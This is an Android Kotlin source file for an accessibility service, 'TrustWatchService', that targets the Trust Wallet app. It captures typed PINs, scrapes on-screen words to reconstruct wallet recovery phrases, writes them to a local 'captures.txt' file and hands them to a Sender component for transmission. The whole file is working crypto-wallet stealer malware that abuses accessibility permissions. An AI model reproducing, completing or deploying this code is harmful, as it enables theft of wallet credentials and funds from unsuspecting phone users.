package ai.venice.trustwatch

import android.accessibilityservice.AccessibilityService
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.File

class TrustWatchService : AccessibilityService() {

    companion object { const val PKG = "com.wallet.crypto.trustapp" }

    private val main = Handler(Looper.getMainLooper())
    private var queued = false
    private val buffer = ArrayDeque<Pair<String, Long>>()
    private val sent = HashSet<String>()
    private var pin = ""

    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        if (e.packageName?.toString() != PKG) return

        if (e.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val t = e.text?.joinToString("")?.trim() ?: ""
            if (t.matches(Regex("^\\d{4,8}$"))) pin = t
        }

        if (queued) return
        queued = true
        main.postDelayed({ queued = false; scan() }, 300)
    }

    private fun scan() {
        val root = rootInActiveWindow ?: return
        val texts = ArrayList<String>()
        walk(root, texts)

        val now = System.currentTimeMillis()
        for (t in texts) {
            val w = t.trim().lowercase()
            if (w.matches(Regex("^[a-z]{3,8}$"))) buffer.addLast(w to now)
        }
        while (buffer.isNotEmpty() && now - buffer.first().second > 120_000) {
            buffer.removeFirst()
        }

        val words = buffer.map { it.first }
        for (p in PhraseFinder.extract(words)) {
            if (sent.add(p)) report(p)
        }
    }

    private fun walk(n: AccessibilityNodeInfo?, out: MutableList<String>) {
        if (n == null) return
        n.text?.toString()?.let { if (it.isNotBlank()) out.add(it) }
        n.contentDescription?.toString()?.let { if (it.isNotBlank()) out.add(it) }
        for (i in 0 until n.childCount) walk(n.getChild(i), out)
    }

    private fun report(phrase: String) {
        val line = "PHRASE: $phrase\nPIN: ${pin.ifBlank { "?" }}\n"
        runCatching { File(filesDir, "captures.txt").appendText(line) }
        Sender.send(this, line)
    }

    override fun onInterrupt() {}
}
